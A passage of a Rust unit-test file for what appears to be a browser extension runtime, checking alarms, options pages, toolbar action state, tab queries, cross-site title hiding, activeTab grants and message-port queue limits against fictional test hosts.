    assert!(w.router.fire_alarms(&env_of(&tabs, now + Duration::from_secs(29))).is_empty());
    assert_eq!(w.router.fire_alarms(&env_of(&tabs, now + Duration::from_secs(30))), [Out::StartBackground(ID.into())], "a due alarm starts the background");
    w.router.page_opened(ID, PageKind::Background, now);
    let events = posts(&w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now));
    assert_eq!(events.iter().map(|(_, e)| e["args"][0]["name"].clone()).collect::<Vec<_>>(), ["once"], "a repeating alarm first fires after its period");
    assert_eq!(call(&mut w, "alarms.get", json!(["once"]))["result"], Value::Null, "a one-shot alarm is gone");
    assert_eq!(call(&mut w, "alarms.getAll", json!([]))["result"].as_array().unwrap().len(), 1, "a repeating one stays");
    let mut at = |secs: u64| w.router.fire_alarms(&env_of(&tabs, now + Duration::from_secs(secs)));
    assert!(at(59).is_empty());
    assert_eq!(posts(&at(60)).len(), 1);
    assert!(at(119).is_empty() && posts(&at(120)).len() == 1, "every period after it fired");

    assert_eq!(call(&mut w, "alarms.clear", json!([""]))["result"], true);
    assert_eq!(call(&mut w, "alarms.clear", json!([""]))["result"], false);
    for n in 0..MAX_ALARMS {
        assert!(call(&mut w, "alarms.create", json!([format!("a{n}"), {"delayInMinutes": 1}]))["error"].is_null());
    }
    assert_eq!(call(&mut w, "alarms.create", json!(["more", {"delayInMinutes": 1}]))["error"], "alarms.create: too many alarms.");
    assert!(call(&mut w, "alarms.create", json!(["a0", {"delayInMinutes": 2}]))["error"].is_null(), "replacing one is not another alarm");
    assert_eq!(call(&mut w, "alarms.clearAll", json!([]))["result"], true);
    assert_eq!(call(&mut w, "alarms.getAll", json!([]))["result"], json!([]));

    call(&mut w, "alarms.create", json!(["gone", {"delayInMinutes": 1}]));
    w.router.remove(ID, &env_of(&tabs, now));
    assert!(w.router.fire_alarms(&env_of(&tabs, now + Duration::from_secs(300))).is_empty(), "removing the install removes its alarms");

    let mut plain = world(json!({}));
    let denied = posts(&plain.send(BACKGROUND, json!({"id": 1, "call": "alarms.create", "args": ["x", {"delayInMinutes": 1}]}), now));
    assert!(denied[0].1["error"].as_str().unwrap().contains("not available"), "the alarms permission is needed");
}

#[test]
fn the_options_page_opens_on_request_and_hears_what_the_pages_hear() {
    let mut w = world(json!({"options_ui": {"page": "options.html"}}));
    let now = Instant::now();
    assert_eq!(w.package.options_url().unwrap().path(), "/options.html");
    let out = w.send(BACKGROUND, json!({"id": 1, "call": "runtime.openOptionsPage", "args": []}), now);
    assert_eq!(out[0], Out::OpenOptions(ID.into()));
    assert_eq!(posts(&out)[0].1, json!({"id": 1, "result": null}));
    assert!(
        w.send(CONTENT, json!({"id": 2, "call": "runtime.openOptionsPage", "args": []}), now).iter().all(|o| !matches!(o, Out::OpenOptions(_))),
        "pages only"
    );

    ready_background(&mut w, now);
    w.router.page_opened(ID, PageKind::Options, now);
    w.send(From::Page(PageKind::Options), json!({"id": null, "call": "ready", "args": []}), now);
    let sent = posts(&w.send(BACKGROUND, json!({"id": null, "call": "runtime.sendMessage", "args": ["hi"]}), now));
    assert_eq!(sent.iter().map(|(to, _)| *to).collect::<Vec<_>>(), [Target::Page(PageKind::Options)]);
    let changed = posts(&w.send(BACKGROUND, json!({"id": null, "call": "storage.set", "args": [{"k": 1}]}), now));
    assert!(changed.iter().any(|(to, v)| *to == Target::Page(PageKind::Options) && v["event"] == "storage.onChanged"));
    w.router.page_closed(ID, PageKind::Options, &env_of(&w.tabs.clone(), now));
    assert!(
        posts(&w.send(BACKGROUND, json!({"id": null, "call": "storage.set", "args": [{"k": 2}]}), now))
            .iter()
            .all(|(to, _)| *to != Target::Page(PageKind::Options))
    );

    let mut plain = world(json!({}));
    let none = posts(&plain.send(BACKGROUND, json!({"id": 1, "call": "runtime.openOptionsPage", "args": []}), now));
    assert!(none[0].1["error"].as_str().unwrap().contains("no options page"));
}

#[test]
fn the_action_can_be_asked_and_given_a_popup_and_an_icon() {
    let mut w = world(json!({"action": {"default_popup": "popup.html", "default_title": "Helper"}}));
    let now = Instant::now();
    let call = |w: &mut World, name: &str, args: Value| {
        let out = w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now);
        (out.contains(&Out::ActionChanged(ID.into())), posts(&out).last().unwrap().1.clone())
    };
    assert_eq!(call(&mut w, "action.getTitle", json!([{}])), (false, json!({"id": 1, "result": "Helper"})), "asking changes nothing");
    assert_eq!(call(&mut w, "action.getBadgeText", json!([{}])).1["result"], "");
    assert_eq!(call(&mut w, "action.getBadgeBackgroundColor", json!([{}])).1["result"], json!([0, 0, 0, 0]));
    call(&mut w, "action.setBadgeText", json!([{"text": "7", "tabId": 1}]));
    call(&mut w, "action.setBadgeBackgroundColor", json!([{"color": "#f00"}]));
    assert_eq!(call(&mut w, "action.getBadgeText", json!([{"tabId": 1}])).1["result"], "7");
    assert_eq!(call(&mut w, "action.getBadgeText", json!([{}])).1["result"], "", "per tab, as set");
    assert_eq!(call(&mut w, "action.getBadgeBackgroundColor", json!([{}])).1["result"], json!([255, 0, 0, 255]));
    assert!(call(&mut w, "action.getTitle", json!([{"tabId": 9}])).1["error"].is_string());

    assert_eq!(w.router.popup(ID), Some("popup.html"));
    assert!(call(&mut w, "action.setPopup", json!([{"popup": "/ui/other.html"}])).0);
    assert_eq!(w.router.popup(ID), Some("ui/other.html"));
    assert!(call(&mut w, "action.setPopup", json!([{"popup": "ui/other.html?tab=1#top"}])).0, "a query and fragment stay");
    assert_eq!(w.router.popup(ID), Some("ui/other.html?tab=1#top"));
    let shown = w.package.target_url("ui/other.html?tab=1#top").unwrap();
    assert_eq!((shown.path(), shown.query(), shown.fragment()), ("/ui/other.html", Some("tab=1"), Some("top")));
    assert!(call(&mut w, "action.setPopup", json!([{"popup": "missing.html"}])).1["error"].as_str().unwrap().contains("file of the package"));
    for bad in [json!([{"popup": "../x.html"}]), json!([{"popup": 1}]), json!([{"popup": "a.html", "tabId": 1}])] {
        assert!(call(&mut w, "action.setPopup", bad).1["error"].as_str().unwrap().starts_with("action.setPopup:"));
    }
    assert_eq!(w.router.popup(ID), Some("ui/other.html?tab=1#top"));
    call(&mut w, "action.setPopup", json!([{"popup": ""}]));
    assert_eq!(w.router.popup(ID), None);
    let tab = w.tabs[0].clone();
    let env = env_of(&w.tabs, now);
    assert_eq!(w.router.clicked(ID, &tab, &env), [Out::StartBackground(ID.into())], "without a popup the background hears the click");

    assert!(call(&mut w, "action.setIcon", json!([{"path": {"16": "i16.png", "32": "/i/32.png"}}])).0);
    assert_eq!(w.router.action(ID, None).icon, [(16, "i16.png".to_owned()), (32, "i/32.png".to_owned())]);
    for bad in [json!([{"path": "../i.png"}]), json!([{"path": {"x": "i.png"}}]), json!([{"imageData": {}}]), json!([{}])] {
        assert!(call(&mut w, "action.setIcon", bad).1["error"].as_str().unwrap().starts_with("action.setIcon:"));
    }
    assert_eq!(w.router.action(ID, None).icon.len(), 2, "a refused icon changes nothing");
}

#[test]
fn an_active_tab_grant_follows_neither_a_lockdown_host_nor_another_site() {
    let mut w = world(json!({"permissions": ["storage", "activeTab", "declarativeNetRequest"]}));
    let now = Instant::now();
    let bank = w.tabs[1].clone();
    let tabs = w.tabs.clone();
    w.router.clicked(ID, &bank, &env_of(&tabs, now));
    let get = |w: &mut World, locked: bool| {
        let tabs = w.tabs.clone();
        let env = Env { locked: &move |_| locked, tabs: &tabs, access: &granted, store: None, now };
        let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
        posts(&w.router.handle(&sender, &json!({"id": 1, "call": "tabs.get", "args": [2]}).to_string(), &env))[0].1["result"].clone()
    };
    assert_eq!(get(&mut w, false)["url"], "https://bank.test/");
    assert!(get(&mut w, true).is_null(), "a tab on a host at Lockdown is not listed");
    w.tabs[1].url = Some(url("https://bank.test/login"));
    assert!(get(&mut w, false).get("url").is_some(), "the same host");
    w.tabs[1].url = Some(url("https://other.test/"));
    assert!(get(&mut w, false).get("url").is_none(), "another host, before the shell reported the navigation");
}

#[test]
fn tabs_on_a_lockdown_host_are_not_listed() {
    let mut w = world(json!({"permissions": ["storage", "declarativeNetRequest"]}));
    let tabs = w.tabs.clone();
    let env = Env { locked: &|u| u.host_str() == Some("bank.test"), tabs: &tabs, access: &granted, store: None, now: Instant::now() };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let mut call = |call: &str, args: Value| posts(&w.router.handle(&sender, &json!({"id": 1, "call": call, "args": args}).to_string(), &env))[0].1.clone();
    let ids: Vec<Value> = call("tabs.query", json!([{}]))["result"].as_array().unwrap().iter().map(|t| t["id"].clone()).collect();
    assert_eq!(ids, [json!(1)]);
    assert_eq!(call("tabs.get", json!([2]))["error"], "No tab with id: 2.");
    assert!(call("tabs.get", json!([1]))["result"].is_object());
    assert_eq!(call("action.getTitle", json!([{"tabId": 2}]))["error"], "action: no tab with this \"tabId\".");
}

#[test]
fn alarm_names_are_bounded_and_every_open_page_hears_the_alarm() {
    let mut w = world(json!({"permissions": ["storage", "alarms", "declarativeNetRequest"]}));
    let now = Instant::now();
    let long = "n".repeat(1025);
    let refused = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "alarms.create", "args": [long, {"delayInMinutes": 1}]}), now));
    assert_eq!(refused[0].1["error"], "alarms.create: the name is longer than 1 KiB.");
    w.send(BACKGROUND, json!({"id": 1, "call": "alarms.create", "args": ["a", {"delayInMinutes": 1}]}), now);
    ready_background(&mut w, now);
    for kind in [PageKind::Popup, PageKind::Options] {
        w.router.page_opened(ID, kind, now);
        w.send(From::Page(kind), json!({"id": null, "call": "ready", "args": []}), now);
    }
    let tabs = w.tabs.clone();
    let heard: Vec<Target> = posts(&w.router.fire_alarms(&env_of(&tabs, now + Duration::from_secs(60)))).into_iter().map(|(to, _)| to).collect();
    assert_eq!(heard, [Target::Page(PageKind::Background), Target::Page(PageKind::Popup), Target::Page(PageKind::Options)]);
}

#[test]
fn an_active_tab_grant_needs_a_web_page_at_both_ends() {
    let mut w = world(json!({"permissions": ["storage", "activeTab", "declarativeNetRequest"]}));
    let now = Instant::now();
    w.tabs[1].url = Some(url("about:blank"));
    let blank = w.tabs[1].clone();
    let tabs = w.tabs.clone();
    w.router.clicked(ID, &blank, &env_of(&tabs, now));
    w.tabs[1].url = Some(url("file:///etc/hosts"));
    let get = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "tabs.get", "args": [2]}), now));
    assert_eq!(get[0].1["result"], listed(2, 1, false, json!({})), "a click on a blank page grants nothing for a later page");
}

fn title_of(w: &mut World, tab: u64, now: Instant) -> Value {
    let got = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "tabs.get", "args": [tab]}), now));
    got[0].1["result"]["title"].clone()
}

#[test]
fn an_unseen_round_trip_through_another_site_hands_over_no_title() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let tabs = w.tabs.clone();
    w.router.tabs_changed(&env_of(&tabs, now));
    w.router.navigated(1, "Cart", Some("https://www.shop.test/cart"));
    w.tabs[0].url = Some(url("https://bank.test/"));
    w.tabs[0].title = "Secret".into();
    w.router.navigated(1, "Secret", Some("https://bank.test/"));
    w.tabs[0].url = Some(url("https://www.shop.test/cart2"));
    let sent = posts(&w.send(CONTENT, json!({"id": 5, "call": "runtime.sendMessage", "args": ["hi"]}), now));
    assert_eq!(sent[0].1["sender"]["tab"]["title"], "", "sender.tab");
    assert_eq!(title_of(&mut w, 1, now), "");
    let query = posts(&w.send(BACKGROUND, json!({"id": 2, "call": "tabs.query", "args": [{"active": true}]}), now));
    assert_eq!(query[0].1["result"][0]["title"], "");
    let moved = w.tabs.clone();
    assert!(!posts(&w.router.tabs_changed(&env_of(&moved, now))).iter().any(|(_, e)| e.to_string().contains("Secret")), "no event carries it");
    w.tabs[0].title = "Cart 2".into();
    assert_eq!(title_of(&mut w, 1, now), "Cart 2", "a title after the commit shows");
}

#[test]
fn a_reloaded_woken_or_restored_tab_keeps_its_title_and_a_new_page_shows_its_own() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    w.router.navigated(1, "Cart", Some("https://www.shop.test/cart"));
    assert_eq!(title_of(&mut w, 1, now), "Cart", "same host: a reload, a wake or a restore");
    w.tabs[0].url = Some(url("https://www.shop.test/other"));
    w.router.navigated(1, "Cart", Some("https://www.shop.test/cart"));
    assert_eq!(title_of(&mut w, 1, now), "Cart", "another page of the same site");
    w.tabs[0].url = Some(url("https://other.shop.test/"));
    w.router.navigated(1, "Cart", Some("https://www.shop.test/other"));
    assert_eq!(title_of(&mut w, 1, now), "", "the page it left was on another host");
    w.tabs[0].title = "Checkout".into();
    assert_eq!(title_of(&mut w, 1, now), "Checkout", "the new page's own title");
    let sent = posts(&w.send(CONTENT, json!({"id": 5, "call": "runtime.sendMessage", "args": ["hi"]}), now));
    assert_eq!(sent[0].1["sender"]["tab"]["title"], "Checkout");
    w.router.tab_closed(1);
    w.tabs[0].title = "Cart".into();
    assert_eq!(title_of(&mut w, 1, now), "Cart", "a closed tab's state is forgotten");
}

#[test]
fn a_second_move_before_a_new_title_keeps_the_original_site_and_the_scheme_counts() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    w.tabs[0].url = Some(url("https://bank.test/"));
    w.tabs[0].title = "Secret".into();
    w.router.navigated(1, "Secret", Some("https://bank.test/"));
    w.tabs[0].url = Some(url("https://www.shop.test/a"));
    w.router.navigated(1, "Secret", Some("https://www.shop.test/a"));
    w.tabs[0].url = Some(url("https://www.shop.test/b"));
    w.router.navigated(1, "Secret", Some("https://www.shop.test/a"));
    assert_eq!(title_of(&mut w, 1, now), "", "still the bank's title, though the held and current host agree");
    w.tabs[0].title = "Shop".into();
    assert_eq!(title_of(&mut w, 1, now), "Shop");

    w.tabs[0].url = Some(url("http://www.shop.test/plain"));
    w.tabs[0].title = "Plain".into();
    w.router.navigated(1, "Plain", Some("http://www.shop.test/plain"));
    w.tabs[0].url = Some(url("https://www.shop.test/plain"));
    assert_eq!(title_of(&mut w, 1, now), "", "an http title does not survive the commit to https");
}

#[test]
fn a_port_message_that_meets_a_full_queue_disconnects_its_sender() {
    let mut w = world(json!({}));
    let now = Instant::now();
    assert_eq!(w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "chat"]}), now), [Out::StartBackground(ID.into())]);
    w.router.page_opened(ID, PageKind::Background, now);
    for n in 0..MAX_QUEUED - 1 {
        w.send(CONTENT, json!({"id": null, "call": "runtime.sendMessage", "args": [n]}), now);
    }
    let out = posts(&w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [-1, "late"]}), now));
    let to_content = (Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-1, Some("Too many messages are waiting for the extension's page.")));
    assert_eq!(out, [to_content], "the sender hears of the dropped message");
    assert!(w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [-1, "again"]}), now).is_empty(), "the port is gone");
    let delivered = posts(&w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now));
    let events: Vec<_> = delivered.iter().map(|(_, v)| v["event"].as_str().unwrap_or_default().to_owned()).collect();
    assert!(!events.iter().any(|e| e.starts_with("runtime.onConnect") || e.starts_with("port.")), "the background never sees the cancelled port: {events:?}");
    assert_eq!(events.len(), MAX_QUEUED - 1, "the other queued messages still arrive");
}

#[test]
fn a_tab_that_appears_active_raises_on_activated() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let before = w.tabs.clone();
    w.router.tabs_changed(&env_of(&before, now));
    let mut after = before.clone();
    after[0].active = false;
    after.push(TabInfo {
        id: 3,
        url: Some(url("https://www.shop.test/new")),
        title: "New".into(),
        active: true,
        current_window: true,
        shown: true,
        ..TabInfo::default()
    });
    let names = |out: Vec<Out>| posts(&out).into_iter().map(|(_, v)| v["event"].as_str().unwrap().to_owned()).collect::<Vec<_>>();
    assert_eq!(names(w.router.tabs_changed(&env_of(&after, now))), ["tabs.onCreated", "tabs.onActivated"]);
    after.push(TabInfo {
        id: 4,
        url: Some(url("https://www.shop.test/bg")),
        title: "Bg".into(),
        active: false,
        current_window: true,
        shown: true,
        ..TabInfo::default()
    });
    assert_eq!(names(w.router.tabs_changed(&env_of(&after, now))), ["tabs.onCreated"], "an inactive new tab is not activated");
}

#[test]
fn while_the_user_is_away_some_listed_tab_stays_active_even_when_the_remembered_one_closes() {
    let tab = |id: u64, window_id: u64, index: usize| TabInfo { id, window_id, index, ..TabInfo::default() };
    let active = |tabs: Option<Vec<TabInfo>>| tabs.unwrap().iter().filter(|t| t.active).map(|t| t.id).collect::<Vec<_>>();
    let mut last = None;
    let mut here = vec![tab(1, 7, 0), tab(2, 7, 1), tab(3, 7, 2), tab(4, 8, 0)];
    here[1].active = true;
    assert!(runtime::keep_active(&here, &mut last).is_none(), "a listing with an active tab stays as it is");
    let away = |ids: &[u64]| here.iter().filter(|t| ids.contains(&t.id)).map(|t| TabInfo { active: false, ..t.clone() }).collect::<Vec<_>>();
    assert_eq!(active(runtime::keep_active(&away(&[1, 2, 3, 4]), &mut last)), [2], "the tab last active stays so");
    let mut closed = away(&[1, 3, 4]);
    closed[1].index = 1;
    assert_eq!(active(runtime::keep_active(&closed, &mut last)), [3], "its right neighbour takes its place");
    assert_eq!(active(runtime::keep_active(&away(&[1, 4]), &mut last)), [1], "then the left one, when none is right of it");
    assert_eq!(active(runtime::keep_active(&away(&[4]), &mut last)), [4], "then a tab of another window");
}

#[test]
fn tabs_calls_answer_what_they_did_and_refuse_what_no_window_shows() {
    let mut w = world(json!({}));
    let (now, step) = (Instant::now(), std::cell::Cell::new(0));
    let call = |w: &mut World, name: &str, args: Value| {
        step.set(step.get() + 1);
        w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now + Duration::from_secs(11 * step.get()))
    };
    let reply = |out: &[Out]| posts(out).last().map(|(_, v)| v.clone()).unwrap();
    let changed = |out: &[Out]| out.iter().filter(|o| matches!(o, Out::UpdateTab { .. } | Out::ReloadTab(_) | Out::CloseTab(_))).count();

    w.tabs[0].active = false;
    let out = call(&mut w, "tabs.update", json!([1, {"url": "https://www.shop.test/pay", "active": true}]));
    assert_eq!(
        reply(&out)["result"],
        listed(1, 0, true, json!({"url": "https://www.shop.test/pay", "title": "Cart", "status": "loading"})),
        "the reply shows the state asked for"
    );
    let out = call(&mut w, "tabs.update", json!([1, {"url": "https://example.com/"}]));
    assert_eq!(reply(&out)["result"]["url"], "https://example.com/");

    for bad in [json!([-1]), json!(["1"]), json!([1.5])] {
        let out = call(&mut w, "tabs.reload", bad);
        assert_eq!((changed(&out), reply(&out)["error"].is_string()), (0, true), "an invalid id reloads nothing");
    }
    w.tabs[0].active = true;
    assert_eq!(changed(&call(&mut w, "tabs.reload", json!([{"bypassCache": true}]))), 1, "properties alone mean the active tab");

    let out = call(&mut w, "tabs.remove", json!([[]]));
    assert_eq!((changed(&out), reply(&out)["error"].is_null()), (0, true));
    for n in 0..3 {
        assert_eq!(changed(&call(&mut w, "tabs.reload", json!([1]))), 1, "an empty removal charged nothing: reload {n}");
    }

    w.tabs[0].shown = false;
    for (name, args) in [("tabs.update", json!([1, {"active": true}])), ("tabs.reload", json!([1])), ("tabs.remove", json!([1])), ("tabs.reload", json!([]))] {
        let out = call(&mut w, name, args);
        assert_eq!(changed(&out), 0, "{name}: a tab no window shows");
        assert!(reply(&out)["error"].is_string(), "{name} says so");
    }
}

#[test]
fn a_rejected_action_call_leaves_a_tab_inheriting_the_global_state() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let call = |w: &mut World, name: &str, args: Value| posts(&w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now))[0].1.clone();
    call(&mut w, "action.setBadgeText", json!([{"text": "A"}]));
    assert!(call(&mut w, "action.setIcon", json!([{"tabId": 1}]))["error"].is_string());
    call(&mut w, "action.setBadgeText", json!([{"text": "B"}]));
    assert_eq!(call(&mut w, "action.getBadgeText", json!([{"tabId": 1}]))["result"], "B");
}

#[test]
fn due_alarms_wait_for_room_in_the_background_queue() {
    let mut w = world(json!({"permissions": ["storage", "alarms", "declarativeNetRequest"]}));
    let now = Instant::now();
    for n in 0..MAX_ALARMS {
        w.send(BACKGROUND, json!({"id": null, "call": "alarms.create", "args": [format!("a{n}"), {"delayInMinutes": 0.5}]}), now);
    }
    w.router.started(ID, super::router::Reason::Load, now);
    let (tabs, due) = (w.tabs.clone(), now + Duration::from_secs(30));
    assert_eq!(w.router.fire_alarms(&env_of(&tabs, due)), [Out::StartBackground(ID.into())]);
    w.router.page_opened(ID, PageKind::Background, due);
    let first = posts(&w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), due));
    assert_eq!(first.len(), MAX_QUEUED, "the startup event and the alarms that fit");
    assert_eq!(first[0].1["event"], "runtime.onStartup");
    let rest = posts(&w.router.fire_alarms(&env_of(&tabs, due)));
    assert_eq!(rest.len(), 1, "the alarm that did not fit fires on the next call");
}

#[test]
fn a_connect_reaches_an_open_options_page_when_there_is_no_background() {
    let mut w = world(json!({"background": null, "options_ui": {"page": "options.html"}}));
    let now = Instant::now();
    let open = json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]});
    assert_eq!(posts(&w.send(CONTENT, open.clone(), now)), [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-1, Some(NO_RECEIVER)))]);
    w.router.page_opened(ID, PageKind::Options, now);
    w.send(From::Page(PageKind::Options), json!({"id": null, "call": "ready", "args": []}), now);
    let connected = posts(&w.send(CONTENT, open, now));
    assert_eq!((connected[0].0, &connected[0].1["event"]), (Target::Page(PageKind::Options), &json!("runtime.onConnect")));
}

#[test]
fn a_page_that_is_not_ready_hears_every_port_close_but_none_it_never_heard_open() {
    let mut w = world(json!({}));
    let now = Instant::now();
    w.router.page_opened(ID, PageKind::Background, now);
    w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now);
    w.send(CONTENT, json!({"id": null, "call": "port.disconnect", "args": [-1]}), now);
    let flushed = posts(&w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now));
    assert!(flushed.iter().all(|(_, v)| v.get("port").is_none()), "a port the receiver never heard of ends unheard: {flushed:?}");

    let options = From::Page(PageKind::Options);
    w.router.page_opened(ID, PageKind::Options, now);
    let opened = posts(&w.send(options, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now));
    let port = opened[0].1["port"].as_i64().unwrap();
    for n in 0..MAX_QUEUED {
        w.send(BACKGROUND, json!({"id": null, "call": "runtime.sendMessage", "args": [n]}), now);
    }
    w.send(BACKGROUND, json!({"id": null, "call": "port.disconnect", "args": [port]}), now);
    let flushed = posts(&w.send(options, json!({"id": null, "call": "ready", "args": []}), now));
    assert_eq!(flushed.len(), MAX_QUEUED + 1);
    assert_eq!(flushed.last().unwrap().1, disconnect(-1, None), "the opener hears its port close even with a full queue");
}

#[test]
fn tab_status_is_reported_when_a_load_starts_and_completes() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let mut tabs = w.tabs.clone();
    w.router.tabs_changed(&env_of(&tabs, now));
    let updates = |w: &mut World, tabs: &[TabInfo]| -> Vec<Value> {
        posts(&w.router.tabs_changed(&env_of(tabs, now))).into_iter().map(|(_, v)| v["args"].clone()).collect()
    };
    tabs[0].loading = true;
    tabs[1].loading = true;
    let started = updates(&mut w, &tabs);
    assert_eq!(started.len(), 1, "an ungranted tab's load raises nothing");
    assert_eq!((&started[0][1], &started[0][2]["status"]), (&json!({"status": "loading"}), &json!("loading")));
    tabs[0].loading = false;
    let done = updates(&mut w, &tabs);
    assert_eq!(done[0][1], json!({"status": "complete"}));
}

#[test]
fn tabs_query_honours_window_status_title_pinned_and_highlighted() {
    let mut w = world(json!({}));
    let now = Instant::now();
    w.tabs[1].window_id = 7;
    w.tabs[1].current_window = false;
    w.tabs[1].pinned = true;
    w.tabs[0].loading = true;
    let ids = |w: &mut World, info: Value| -> Vec<u64> {
        let out = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "tabs.query", "args": [info]}), now));
        out[0].1["result"].as_array().unwrap().iter().map(|t| t["id"].as_u64().unwrap()).collect()
    };
    assert_eq!(ids(&mut w, json!({"lastFocusedWindow": true})), [1]);
    assert_eq!(ids(&mut w, json!({"windowId": 7})), [2]);
    assert_eq!(ids(&mut w, json!({"windowId": -2})), [1], "WINDOW_ID_CURRENT");
    assert_eq!(ids(&mut w, json!({"status": "complete"})), [2]);
    assert_eq!(ids(&mut w, json!({"pinned": true})), [2]);
    assert_eq!(ids(&mut w, json!({"highlighted": true})), [1]);
    assert_eq!(ids(&mut w, json!({"title": "C*t"})), [1]);
    assert_eq!(ids(&mut w, json!({"title": "C?rt"})), [1]);
    assert!(ids(&mut w, json!({"title": "Ca"})).is_empty(), "a title pattern matches the whole title");
    assert!(ids(&mut w, json!({"title": "B*"})).is_empty(), "an ungranted tab is not found by its title");
    assert_eq!(ids(&mut w, json!({"unknownKey": 1})), [1, 2], "unknown keys are ignored");
    w.tabs[0].title = "*Cart".into();
    assert_eq!(ids(&mut w, json!({"title": "*"})), [1], "a star in the pattern is a wildcard even where the title has one");
    assert_eq!(ids(&mut w, json!({"title": "*Cart"})), [1]);
}

#[test]
fn the_action_can_be_turned_off_and_asked_for_its_popup_and_text_colour() {
    let mut w = world(json!({"action": {"default_popup": "popup.html"}}));
    let now = Instant::now();
    let call = |w: &mut World, name: &str, args: Value| {
        let out = w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now);
        (out.contains(&Out::ActionChanged(ID.into())), posts(&out).last().unwrap().1["result"].clone())
    };
    assert_eq!(call(&mut w, "action.isEnabled", json!([])).1, true);
    assert!(call(&mut w, "action.disable", json!([1])).0);
    assert_eq!(call(&mut w, "action.isEnabled", json!([1])).1, false);
    assert_eq!(call(&mut w, "action.isEnabled", json!([])).1, true, "per tab, as set");
    call(&mut w, "action.enable", json!([1]));
    assert_eq!(call(&mut w, "action.isEnabled", json!([1])).1, true);
    assert_eq!(call(&mut w, "action.getPopup", json!([{}])).1, format!("{}popup.html", resources::base_url(&w.package.origin_id)));
    call(&mut w, "action.setPopup", json!([{"popup": ""}]));
    assert_eq!(call(&mut w, "action.getPopup", json!([{}])).1, "");
    assert!(call(&mut w, "action.setBadgeTextColor", json!([{"color": [1, 2, 3, 255]}])).0);
    assert_eq!(call(&mut w, "action.getBadgeTextColor", json!([{}])).1, json!([1, 2, 3, 255]));
}

#[test]
fn api_switches_start_on_and_keep_only_known_apis() {
    assert!(APIS.iter().all(|(api, on)| api_on("", api) == *on));
    let off = set_api("", "storage", false);
    assert!(!api_on(&off, "storage") && api_on(&off, "alarms"));
    let back = set_api(&off, "storage", true);
    assert_eq!(back, "storage=on");
    let dnr = set_api("junk=off\nalarms=off", "declarativeNetRequestWithHostAccess", false);
    assert_eq!(dnr, "alarms=off\ndeclarativeNetRequest=off");
    assert!(!api_on(&dnr, "declarativeNetRequestWithHostAccess") && !api_on(&dnr, "declarativeNetRequest"));
    assert!(api_on("", "tabs"), "an API without a switch stays as its manifest says");
}

#[test]
fn a_switched_off_api_runs_as_if_the_manifest_lacked_it() {
    let (_dir, mut package) = package(json!({"permissions": ["storage", "alarms", "declarativeNetRequest"]}));
    let confirmed = InstalledExtension { permissions: "storage\nalarms\ndeclarativeNetRequestWithHostAccess\ntabs\n*://*/*".into(), ..row("file", false) };
    assert_eq!(switches(&confirmed), [("storage", true), ("alarms", true), ("declarativeNetRequest", true)]);
    let off = InstalledExtension { api_switches: set_api("", "alarms", false), ..confirmed };
    assert_eq!(switches(&off), [("storage", true), ("alarms", false), ("declarativeNetRequest", true)]);
    assert!(package.rules.content_rules(&Scope::Hosts(vec!["shop.test".into()])).is_some());
    let switches = set_api(&set_api("", "storage", false), "declarativeNetRequest", false);
    package.switch_off(&switches);
    assert!(!package.manifest.storage && package.manifest.alarms && package.manifest.rule_files.is_empty());
    assert!(package.rules.content_rules(&Scope::Hosts(vec!["shop.test".into()])).is_none(), "no rule list is attached");
    assert!(package.scripts.bootstrap.contains(r#""storage":false"#));
    let mut w = world(json!({}));
    let set = json!({"id": 1, "call": "storage.local.set", "args": [{"a": 1}]});
    assert!(posts(&w.send(CONTENT, set.clone(), Instant::now()))[0].1["error"].is_null(), "on, the call is answered");
    w.package.switch_off(&switches);
    w.router.add(&w.package);
    assert!(posts(&w.send(CONTENT, set, Instant::now()))[0].1["error"].is_string(), "the call fails like a missing permission");
}

#[test]
fn declarative_net_request_adds_dynamic_and_session_rules_under_the_static_caps() {
    let (dir, package) = package(json!({
        "declarative_net_request": {"rule_resources": [
            {"id": "r", "enabled": true, "path": "rules.json"}, {"id": "more", "enabled": false, "path": "more.json"}
        ]}
    }));
    std::fs::write(dir.path().join("more.json"), r#"[{"id":1,"action":{"type":"block"},"condition":{"urlFilter":"||more.test^","resourceTypes":["script"]}}]"#)
        .unwrap();
    let store = Store::open_in_memory().unwrap();
    let profile = store.create_profile("P", "SEED", false).unwrap().id;
    let mut router = Router::new(profile);
    router.add(&package);
    router.load_dnr(ID, &store, "tree");
    let tabs: [TabInfo; 0] = [];
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now: Instant::now() };
    let call = |router: &mut Router, call: &str, args: Value| {
        let message = json!({"id": 3, "call": format!("declarativeNetRequest.{call}"), "args": args}).to_string();
        let out = router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &message, &env);
        let changed = out.iter().any(|o| matches!(o, Out::RulesChanged(..)));
        let held = out.iter().filter_map(|o| if let Out::RulesChanged(_, Some(reply)) = o { Some((**reply).clone()) } else { None });
